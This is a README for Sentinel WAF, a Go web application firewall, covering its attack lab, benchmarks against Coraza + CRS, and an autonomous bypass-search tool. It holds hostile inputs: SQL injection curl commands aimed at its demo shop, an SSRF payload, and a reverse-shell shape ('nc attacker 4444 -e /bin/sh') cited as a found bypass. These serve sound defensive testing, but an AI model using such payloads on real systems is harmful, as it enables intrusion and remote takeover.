# Sentinel WAF

![ci](https://github.com/Ashel7577/sentinel-waf/actions/workflows/ci.yml/badge.svg)

## Live demo: attack it, then watch it defend itself

**User handbook (every feature, with screenshots):** [docs/HANDBOOK.md](docs/HANDBOOK.md) · **Download and run it yourself:** [latest release](https://github.com/Ashel7577/sentinel-waf/releases/latest) for Windows, macOS and Linux (x86-64 and ARM64), plus a ready-to-deploy console bundle · [Walkthrough](docs/WALKTHROUGH.md)

**Console:** https://sentinel-soc.natziai.workers.dev · sign in with `demo` / `sentinel-demo`, open the **Attack lab**, choose an attack, set **protection ON or OFF**, run it, and watch the defence pipeline (attacker → Cloudflare edge → engine → brain → shop) fill in live.

![Attack lab: SQL injection with protection ON](docs/handbook/06-lab-stopped-on.png)

### The attack lab

The target is **NovaGear**, a small shop that runs as its own Cloudflare Worker with **no public address**. Sentinel reaches it over a private service binding, the way a WAF sits in front of an origin. The shop is a genuinely vulnerable security-training target (the DVWA / OWASP Juice Shop idea): the headline attacks really execute against throwaway, fake-data structures — SQL injection runs on a real SQLite database, command injection on a tiny shell emulator, path traversal on an in-memory filesystem, NoSQL injection on a real operator matcher, and XSS is reflected or stored unescaped — so a breach is real ground truth, not pattern matching. It reports each breach to the console, which is how it tells "blocked" from "got through and worked". All data is fake and the shop is reachable only through Sentinel.

The lab has 18 attacks with real payloads, each mapped to OWASP, MITRE ATT&CK and the tool it imitates:

| Group | Attacks |
|---|---|
| Recon | Nikto / dirsearch path scan |
| Injection | SQL injection (sqlmap), reflected and stored XSS (Dalfox), OS command injection (commix), path traversal (dotdotpwn), SSRF (SSRFmap), SSTI (tplmap), XXE, NoSQL injection, web-shell upload, open redirect |
| Known CVE | Log4Shell, including obfuscated JNDI forms |
| Account attacks | Hydra brute force on one account, credential stuffing from 32 addresses |
| Bots & availability | HTTP flood, botnet DDoS, catalogue scraping |

Measured with the same lab against the edge (`wrangler dev`, real timing):

| Attack | Protection OFF | Protection ON |
|---|---|---|
| SQL injection | 18 of 21 requests breached the shop | 0 breached; source blocked at confidence 0.919 |
| OS command injection | 11 of 12 breached | 0 |
| Path traversal | 11 of 12 breached | 0 |
| Hydra brute force | admin account taken over at attempt 45 | account protected after 10 failures, source blocked; attempt 45 never arrives |
| Real shoppers | 0 blocked | 0 blocked |

The lab also found real gaps, which were fixed and turned into tests:

- **SSRF:** `http://127.0.0.1:8080/admin` got through, which led to new rule 9021.
- **Botnet DDoS and scraping:** both were missed at first; the brain's thresholds were tuned from the measured rates.
- **Monitor-only mode:** a bug made the brain repeat its decision on every request; fixed.

Open redirect is the one that still sneaks through, and honestly there's no clean way to write a signature for it: a link to some other site looks exactly like a normal value. So the first request gets in. But the brain notices the shop just bounced someone off-site, locks `?url` down to same-site paths for everyone, and the next four tries bounce off. CI runs every attack against the Worker on each push.

### Attack anatomy (v1.3): watch one attack, one request at a time

The attack lab is great for the big picture, but if you actually know security you want to see the details. What exactly got sent? Which check caught it? Why did the brain decide to block, and when? That's what the **Attack anatomy** page is for.

Pick an attack and hit Replay. Its real requests go through the exact same pipeline the live sensor uses, but in a separate sandbox brain, so you can poke at it as much as you like without messing up the live run. Click any request and you get:

- **What Sentinel actually received**, then how it got decoded step by step (`%252f` → `%2f` → `/`), which checks ran on each part, and every rule that fired with its score against the block line of 5.
- **Who stopped it**: the brain, a virtual patch, the ownership check, the signatures, or nobody (then you see what the shop answered and whether the attack worked).
- **What the brain was thinking**: a chart of its confidence climbing towards the watch / challenge / block lines, and every decision with the evidence behind it.
- **Did it stick?** The *fresh attacker* button sends the attack again from an address the brain has never seen. Blocking the original IP can't help there, so if it still gets stopped you know the fix is real.
- **The bug and the fix**: the sloppy code the shop is pretending to run, how you'd fix it properly, and where it sits in OWASP 2025 / CWE / CAPEC. There's also a line on what's still risky.

**Virtual patching** is the new trick that does the "fixing" part. While normal people shop, the brain quietly learns what each parameter looks like. `/api/products?id`, for example, has only ever been a number. When someone starts attacking a parameter, the brain locks that shape in for everyone, so even a payload no signature has seen before gets turned away. It won't do this alone unless it's seen at least 12 normal values and they all fit; otherwise it asks you to approve first. On top of that there's an **ownership check**: if you ask for an order your session was never shown, you don't get it (that's the classic IDOR / BOLA bug).

Here's what the sandbox showed with protection on, including the fresh-attacker check:

| Attack | Who stopped it | What got locked down | Fresh attacker got in |
|---|---|---|---|
| SQL injection | 3 signatures, 2 virtual patch, 16 brain | `?id` must be a number | 0 / 4 |
| OS command injection | 2 signatures, 2 virtual patch, 8 brain | `?host` must be a plain name | 0 / 4 |
| Open redirect | first one got through, then 4 brain | `?url` must stay on the site | 0 / 4 |
| Path traversal | 6 signatures, 6 brain | patch waiting for your OK (only 11 samples learned) | 0 / 4 |
| Password brute force | 10 wrong guesses reached the shop, then 50 brain | admin account protected, source blocked | 0 / 4 |

To try it: open the console, go to **Attack anatomy** in the sidebar (or hit "Open the step-by-step anatomy" on any attack card), choose an attack, and press Replay. Flip to protection OFF if you want to see the damage it does to an unprotected shop.

| | |
|---|---|
| ![SQL injection anatomy](docs/v1.3/1-anatomy-sqli.png) | ![Open redirect anatomy](docs/v1.3/2-anatomy-redirect.png) |
| ![Brute force anatomy](docs/v1.3/3-anatomy-bruteforce.png) | ![Virtual patches](docs/v1.3/4-brain-virtual-patches.png) |

### The SOC console

Every view reads the same event log, so their numbers agree with the dashboard.

- **Operations:** the attack lab; the **Security assistant**, which answers common security questions and live questions such as "why was 203.0.113.21 blocked?"; incidents; **cases** that the brain opens automatically for every incident; the response brain; and tiered P1–P4 alerts (console, desktop, Telegram).
- **Investigate:** **Forensics**, a per-source reconstruction with the attributed tool, attack techniques, the layer-by-layer safeguard chain, root cause, response-time metrics and a SHA-256 evidence hash chain; the **Analyst toolkit** (below); a Wireshark-style protocol analyser with pcapng export; traffic statistics (protocol hierarchy, conversations, endpoints, IO graph, expert info); Zeek-format `http.log`, `conn.log` and `notice.log`; threat hunting; and a payload decoder.
- **Detection & intel:** the engine's 60-rule catalogue; the brain's detections as **Sigma** rules; a rule lab; MITRE ATT&CK coverage; and IOCs exported as CSV or **STIX 2.1**.
- **Reporting & platform:** a PDF run report, evidence export, and a security-architecture page with a NIST CSF 2.0 controls matrix that lists its gaps.

**Analyst toolkit.** Each tool runs in the browser on data you paste in, and nothing is sent anywhere.

| Tool | What it does |
|---|---|
| Phishing URL analyser | Flags typosquats, homoglyphs, punycode, brand-in-subdomain, IP hosts, `@` tricks, shorteners and off-site redirects |
| E-mail header analyser | Reads SPF / DKIM / DMARC and the Received path to the origin IP; flags From, Reply-To, Return-Path and display-name mismatches and phishing-kit markers |
| Cisco IOS config auditor | Runs 27 CIS-style hardening checks, each with the exact fix; decodes any type 7 passwords it finds |
| Cisco type 7 decoder | Reverses type 7 passwords, and shows how weak they are by encoding one |
| Syslog analyser | Reads Cisco IOS / ASA syslog and alerts on brute force, a success after failures, configuration changes, ACL port scans, port-security events and rogue DHCP |
| Blocklist export | Turns the brain's live decisions into a Cisco IOS ACL, ASA object-group, iptables, nftables, nginx or Cloudflare rule |
| Subnet calculator | Gives network, broadcast, host range, wildcard mask and address scope |
| Hash tools | Identifies hash formats (bcrypt, Cisco 5/8/9, md5crypt, SHA-x, ...) and computes MD5 / SHA hashes of text or files |
| Report writer | Builds a Markdown incident report from a live incident |

**Security assistant.** A retrieval engine (BM25) over 60 curated answers covering web attacks, accounts and bots, phishing, SOC process, hardening, Cisco and networking, and Sentinel itself. It also answers live questions about the run from the event log: an IP address, a rule number, an incident id, active enforcement, breaches or false positives. It is not a generative model. When nothing matches well enough it says it does not know, and that behaviour is tested.

The toolkit, the forensics engine and the assistant have 31 unit tests (`node --test console/test`), which CI runs on every push. [docs/SOC-CONSOLE.md](docs/SOC-CONSOLE.md) is the analyst's guide to every view.

You can attack it yourself too. Your requests use your real IP and show up live in the attack lab's terminal:

```bash
curl -i "https://sentinel-soc.natziai.workers.dev/shop/api/products?id=1%27%20OR%20%271%27=%271"   # 403, blocked by the engine
curl -i "https://sentinel-soc.natziai.workers.dev/shop/api/products?id=3"                          # 200, allowed
```

![Attack lab](docs/v1/02-live-mid-attack.png)

### Earlier recorded run (v1.0, fixed four-stage plan, R-20261129034750)

Every number below was counted from that run's event log, which is published next to the report: [`events.jsonl`](docs/v1/run-R-20261129034750.events.jsonl), [`pcapng`](docs/v1/run-R-20261129034750.pcapng), [PDF report](docs/v1/Sentinel-Live-Attack-Report.pdf).

| Actor | Requests | Blocked by signatures | Dropped (brain block) | Challenged (brain) | Reached the app | Compromised |
|---|---|---|---|---|---|---|
| Recon: Nikto-style scan | 30 | 30 | 0 | 0 | 0 | 0 |
| SQL injection: sqlmap payloads | 44 | 5 | 39 | 0 | 0 | 0 |
| Credential stuffing: 32 addresses | 140 | 0 | 0 | 127 | 13 failed logins | 0 |
| Exploit chain from a new address | 24 | 3 | 21 | 0 | 0 | 0 |
| **Real users** (8 sessions) | 167 | 0 | 0 | 0 | 167 | 0 |

Six more exploit requests (Log4Shell and Shellshock payloads) were answered by Cloudflare's own managed rules before they reached the Worker, so they are not in Sentinel's log.

What the brain did, with no human involved except where its guardrail requires one:

| t | Decision | Confidence | Evidence |
|---|---|---|---|
| +3.8 s | watchlist 203.0.113.77 (P3) | 0.452 | 6 probes of sensitive paths, attack-tool user agent |
| +17.7 s | **block** 203.0.113.77 (P1) | 0.925 | 4 SQLi requests blocked inline, on the watchlist, sqlmap user agent |
| +38.1 s | **challenge** the stuffing bot's fingerprint (P2) | 0.711 | 13 failed logins from 13 addresses, 100% failure rate |
| +38.1 s | recommend blocking 198.51.100.0/24: **needs a human** | 0.711 | wider than one address, so it waits for SOC approval |
| +61.4 s | **block** 192.0.2.15 (P1) | 0.946 | 3 exploit families + same client fingerprint as the blocked attacker |
| +106 s / +116 s | both incidents contained | — | no hostile request for 45 s; 0 requests got through after the actions |

Confidence is a noisy-OR over the evidence, `1 − Π(1 − pᵢ)`, so every number in that table can be recomputed by hand from the weights in [`internal/brain`](internal/brain/brain.go).

**Simulated, and why.** A browser has one IP address and cannot set `User-Agent`. The attack runner therefore names the source address (RFC 5737 / RFC 2544 test ranges only) and the tool's user agent in `X-Sim-*` headers. The edge honours those headers only with the token it issued for that run. Ethernet/IP/TCP framing in the pcapng is reconstructed around the real HTTP bytes. Everything else is real, including the engine, the brain, the blocks and the counts. CI runs the same attack against a local copy of the Worker on every push and fails the build if any real user is blocked or any request compromises the shop.

| | |
|---|---|
| ![Incident](docs/v1/04-incident.png) | ![Protocol analyser](docs/v1/06-analyser.png) |
| ![Brain](docs/v1/05-brain.png) | ![Rule lab](docs/v1/08-rule-lab.png) |

The console also includes a Wireshark-style protocol analyser with pcapng export, threat hunting, a rule lab, evidence export, and a separate admin portal for users, plans, access requests and the brain's monitor-only switch. Source: [`console/`](console).

---

I built Sentinel because my first WAF project didn't hold up when I looked at it honestly. It was mostly regexes, the "ML" part never actually ran, and I had no idea how good or bad it really was. So this time the rule was simple: every claim has to come with a number, and the number has to come from data I didn't write myself.

Sentinel is a reverse proxy written in Go that sits in front of a web app and blocks attacks before they reach it. Instead of matching keywords, it tokenizes input the way a database would. That is the difference between blocking `' OR 1=1--` and letting `O'Reilly and sons` through. To keep myself honest, I benchmarked it head to head against **OWASP Coraza + Core Rule Set v4**, the open-source WAF most people actually deploy, on the exact same requests.

![Live dashboard](docs/dashboard.png)

**New here? Read [How it works](docs/HOW-IT-WORKS.md)** for a step-by-step walkthrough with diagrams and screenshots.

## Structural attacks: the parser-differential guard

Most WAF bypasses of the last two years leave the payload alone and change the request's *structure*. [WAFFLED](https://arxiv.org/abs/2503.10846) (ACSAC 2025) found 1,207 of them in AWS, Azure, Cloudflare, Google Cloud Armor and ModSecurity: the WAF parses the body one way, the web framework parses it another way, and the payload travels in the part only the application reads. CVE-2026-41508 (Coraza) and CVE-2026-21876 (OWASP CRS) are the same class.

Sentinel reads every body the way several parsers would ([`internal/parsediff`](internal/parsediff)):

- **Go's own parsers** (`mime/multipart`, `encoding/json`, `net/url`), so for a Go backend the WAF inspects exactly what the handler receives. A test checks this against `net/http` itself.
- **A strict RFC reading.**
- **The lenient behaviours other frameworks have**: LF-only multipart, parts after the closing delimiter, duplicate `name=` / `filename=` / `filename*`, two boundaries, duplicate JSON keys, case-variant keys (Go's `encoding/json` maps `ROLE` onto `Role`), comments and trailing commas in JSON, trailing JSON documents, `;` parameter separators, comma-joined duplicate parameters (HTTP parameter pollution), Content-Type/body mismatches and exotic charsets.

Every value from every reading is inspected. If the readings disagree in a way that changes what a backend receives, the request is scored (rule ids 7xxx), so it can be blocked even when no payload is recognised.

**Attack lab, run in CI on every push** ([`bench/compare/attacklab`](bench/compare/attacklab)). It fires 17 attacks at a real Go application three ways: directly, to prove whether the payload reaches the app; through Coraza + OWASP CRS v4.25 (PL1); and through Sentinel.

| | Payload reached the unprotected Go app | Coraza + CRS let through | Sentinel let through |
|---|---|---|---|
| 17 attacks (5 classic, 12 structural) | 12 | 2 (one of them live) | **0** |

The one live miss for CRS is a command injection inside a JSON body. Several structural tricks do not deliver to a Go app, because Go's parsers are strict there; they target frameworks that accept them, and the table says so per attack. The CI artifact `attacklab-evidence-pack` holds the full per-attack table, the hash-chained evidence, and the analyst's incident report.

## Evidence and the built-in analyst

Start the proxy with `-evidence evidence.jsonl` and every blocked or flagged request is preserved as evidence:

- the full request, with SHA-256 digests of the raw request and the body;
- the verdict and every finding.

Records are kept in an append-only **SHA-256 hash chain**. Editing, deleting or reordering any record breaks verification (`sentinel-report verify`). Cookie and Authorization values are stored only as digests.

The analyst turns that evidence into an incident report: at `/report` and per incident at `/incident?id=` on the admin port, or offline with `sentinel-report report -out report.html`. For each incident the report gives:

- the technique, with CWE, CAPEC and MITRE ATT&CK ids;
- how the attack works and what it would have done;
- exactly which field and value triggered which rule;
- why the score crossed the threshold;
- how to fix the application;
- the raw request, the hashes, and a reproduction command.

![Incident report](docs/incident-report.png)

**Live demo:** `bash scripts/demo.sh` builds everything, sends real benign traffic and 11 attacks through the proxy, verifies the evidence and writes the report. See [docs/DEMO.md](docs/DEMO.md) for the 10-minute walkthrough.

## Autonomous evaluation engine

[`sentinel-autoeval`](cmd/sentinel-autoeval) attacks the WAF on its own and decides what to try next from the WAF's own responses. It works the way published WAF testers do (GoTestWAF's placement-by-encoding matrix, WAF-A-MoLE / AdvSQLi mutation search):

1. **Seeds**: 16 attacks across SQL injection, XSS, command injection and path traversal.
2. **Placements**: each seed goes into 11 positions. Five are classic: query, form, JSON, header, cookie. Six are structural (parser-differential).
3. **Adaptive search**: every attack the WAF blocks is kept and mutated with 10 evasion transformations (encodings, case, SQL comments, MySQL versioned comments, full-width Unicode, ...), generation after generation, until nothing caught is left to mutate.
4. **Backend oracle**: every request is also sent to a demo app that echoes what it parsed. A block only counts against an attack that actually reached an application parameter, and a "bypass" means the payload really got through.
5. **Auto-tuning**: detection and false positives are measured at paranoia levels 1-4, and the best point within a 0.5% false-positive budget is recommended.
6. **Evidence and report**: blocked attacks and any bypass go into the SHA-256 hash chain. The report renders to a PDF with screenshots and keeps a run history: the tuning loop.

**It found a real gap.** The first run against the v0.2 rules found 12 confirmed bypasses: reverse shells written as `nc attacker 4444 -e /bin/sh` (host and port before `-e`), plus case-swapped and comment-prefixed variants. Rule 3004 was rewritten from those findings and the four shapes were added to the regression corpus. The next run found nothing:

| Run | Attacks | Reached the app | Detection | Bypasses | False positives |
|---|---|---|---|---|---|
| 1 — rules at `ac9c05c` | 3,817 | 364 | 96.7% | 12 | 0% |
| 2 — after the fix | 3,817 | 364 | **100%** | **0** | 0% |

Inspection latency in that run: p50 45 µs, p99 236 µs. CI runs the engine on every push and **fails the build if it finds any bypass**.

**Full report (PDF, with screenshots):** [docs/Sentinel-WAF-Autonomous-Evaluation.pdf](docs/Sentinel-WAF-Autonomous-Evaluation.pdf)

![Autonomous evaluation report](docs/autoeval-report.png)

```bash
go run ./cmd/sentinel-autoeval -out autoeval-out -label "my run"   # campaign + tuning + evidence + report.html
```

## Results

These are GitHub CI numbers on Linux, regenerated on every push. Download them from the `compare-results` and `gotestwaf-report` artifacts of any run.

**Third-party corpus vs OWASP Coraza + CRS v4.25.** Attacks come from [SecLists](https://github.com/danielmiessler/SecLists) (SQLi, XSS, LFI, commix command injection). Benign traffic is 37,728 lines: two full public-domain novels, 2,454 real browser User-Agents, 4,751 web paths and 10,735 names. Every payload is tested in the query string, form body, JSON body and a header, at paranoia level 1 with a block threshold of 5 for both WAFs. The sample is 400 per category.

| | Sentinel WAF | Coraza + OWASP CRS v4.25 |
|---|---|---|
| Command injection | **100.0%** | 43.1% |
| SQL injection | **76.1%** | 46.4% |
| Path traversal / LFI | 64.5% | **69.6%** |
| XSS | **98.6%** | 94.4% |
| **Detection, query + form + JSON** | **83.1%** | 71.1% |
| **False positives** | **0.0%** | 0.3% |
| Latency per request, mean / p99 | **46 µs / 193 µs** | 1.19 ms / 4.93 ms |

On the full unsampled set, Sentinel wrongly blocks **4 of 150,912** benign requests.

**Independent test: [GoTestWAF](https://github.com/wallarm/gotestwaf)** (Wallarm), run against the live proxy in CI:

| Attacks blocked | API attacks blocked | Normal requests passed | Overall |
|---|---|---|---|
| 46% | 57% | 97.9% | **64.5%** |

This is the weakest result, and I'm leaving it visible on purpose. GoTestWAF re-encodes payloads (Base64, JS Unicode) and sends them through gRPC, GraphQL and SOAP. It also found a real padding-bypass bug, which is now fixed with a regression test. The [known gaps](docs/HOW-IT-WORKS.md#5-known-gaps-the-honest-list) section lists what's next.

**Caveats:**
- At paranoia level 1, CRS deliberately does not inspect arbitrary custom headers, so the headline row excludes headers.
- CRS ships far more than injection rules (protocol enforcement, response inspection). Sentinel only inspects requests.
- Path traversal is the one category where CRS wins.

## How it works

```
client ─► Sentinel (reverse proxy) ─► upstream app
            │
            ├─ size limit, per-IP token bucket rate limit
            ├─ extract every input: path + segments, query, form, nested JSON,
            │   XML text/attributes, multipart fields + raw filenames, headers,
            │   cookies (lenient parser), parameter / JSON key names
            ├─ normalize: bounded multi-pass URL / %u / HTML entity / \x \u decoding,
            │   overlong UTF-8, Unicode confusables (∕ ʼ ＜), fullwidth folding,
            │   NUL stripping, whitespace canonicalization, SQL comment unwrapping
            ├─ analyse each value
            │   ├─ SQLi: tokenizer, evaluated in 3 contexts (raw / inside '…' / inside "…")
            │   ├─ XSS: tag, event-handler, attribute and JS-string break-out analysis
            │   ├─ command injection: separator scan + shell-word lookup
            │   ├─ traversal / LFI: dot-dot sequences, sensitive files, stream wrappers
            │   └─ rule file: JSON regex rules behind an Aho-Corasick literal prefilter
            ├─ anomaly score (CRS-compatible severities) ≥ threshold → 403
            └─ JSON logs, request IDs, Prometheus metrics, live dashboard
```

The SQLi engine tokenizes input instead of matching keywords. Injection means the token stream breaks out of its assumed context into SQL structure: a closing quote followed by a real condition, a comment terminator, `UNION SELECT`, a stacked statement, a tautology like `x=x`, or a time-delay function. That is why `O'Reilly and sons`, `select a plan from the list` and real novel prose such as `"And he is admirably suited for it"` pass, while `x' AND email IS NULL; --` and `/*!50000UNION*/ /*!50000SELECT*/` are blocked.

There are no external dependencies: the WAF uses only the Go standard library.

## Run it

```bash
go build -o bin/ ./cmd/...
./bin/target -listen 127.0.0.1:8000                       # demo upstream (simulates sinks, executes nothing)
./bin/waf -listen :8080 -upstream http://127.0.0.1:8000 -evidence evidence.jsonl   # dashboard on http://127.0.0.1:9090
./bin/trafficgen -url http://127.0.0.1:8080 -rps 20       # optional: live mixed traffic for the dashboard

curl "localhost:8080/search?q=1'%20UNION%20SELECT%20password%20FROM%20users--"   # 403
curl "localhost:8080/search?q=O'Reilly"                                          # 200
```

| Flag | Default | Description |
|---|---|---|
| `-monitor` | off | Shadow mode: log and score, never block. Use it to roll out safely. |
| `-threshold` | 5 | Anomaly score that blocks. One critical finding is enough. |
| `-paranoia` | 1 | 1–4. Higher enables noisier checks. |
| `-rules file.json` | embedded | Rule file, hot-reloaded on change. Invalid edits are rejected. |
| `-rate` / `-burst` | off | Per-IP rate limit. |
| `-max-body` | 1 MiB | Request body limit (413 above it). |
| `-log file` | stdout | Structured JSON logs. |
| `-evidence file.jsonl` | off | Hash-chained evidence of blocked and flagged requests; enables `/report`, `/incident`, `/verify`. |

Admin endpoints are on `-admin` (localhost only): `/` dashboard, `/stats` JSON, `/metrics` Prometheus, `/healthz`, plus `/report`, `/report.md`, `/incident?id=`, `/evidence` and `/verify` when evidence capture is on.

## Reproduce the numbers

```bash
go test -race ./...                                        # unit + corpus regression tests
go test -bench . -benchmem ./internal/waf/                 # engine benchmarks
go run ./cmd/eval -corpus eval/corpus                      # built-in corpus
bash scripts/fetch-external.sh                             # download third-party corpora
go run ./cmd/eval -corpus eval/external -misses misses.tsv # every miss / false positive listed
cd bench/compare && go run . -corpus ../../eval/external -max 400   # head-to-head vs Coraza + CRS
```

CI runs all of the above on every push. It also runs **[GoTestWAF](https://github.com/wallarm/gotestwaf)** (Wallarm's independent WAF test suite) against the live proxy, and publishes the report as a build artifact.

## Layout

```
cmd/waf            proxy binary            internal/detect      SQLi / XSS / cmdi / traversal analysers
cmd/target         safe demo upstream      internal/normalize   decoding + canonicalization
cmd/eval           detection / FP harness  internal/waf         input extraction, rules, scoring engine
bench/compare      vs Coraza + CRS         internal/ahocorasick multi-pattern prefilter (DFA)
eval/corpus        regression corpus       internal/server      proxy, rate limit, metrics, dashboard
cmd/sentinel-report verify / report     internal/parsediff   multi-parser body readings + disagreements
bench/compare/attacklab live campaign   internal/evidence    SHA-256 hash-chained evidence vault
scripts/demo.sh    one-command live demo   internal/analyst     technique knowledge base + incident reports
cmd/sentinel-autoeval autonomous eval   internal/redteam     adaptive attack search, oracle, tuning, report
                                        internal/testapp     demo backend that echoes what it parsed
```

Project docs: [threat model](docs/THREAT_MODEL.md) · [security policy](SECURITY.md) · [changelog](CHANGELOG.md) · [demo script](docs/DEMO.md).

## Limitations and next steps

- Response inspection and outbound data-leak detection are not implemented.
- The parser-differential guard models Go exactly and other frameworks' *known* lenient behaviours. The next step is a per-framework differential harness (Flask, Express, Spring, Laravel as CI services) that measures each framework's parse of the WAFFLED grammars, so per-backend profiles are measured rather than modelled.
- Path traversal (64.5%, the one category where CRS wins) needs work. The next step is a path canonicalizer that resolves `..` sequences against a virtual root.
- The ML stage from the original plan is not built yet: a character n-gram model trained on CSIC 2010, evaluated with a source-disjoint split.
- GoTestWAF coverage: NoSQL, mail-header injection, Base64-encoded payloads, GraphQL and gRPC bodies.

## License

MIT
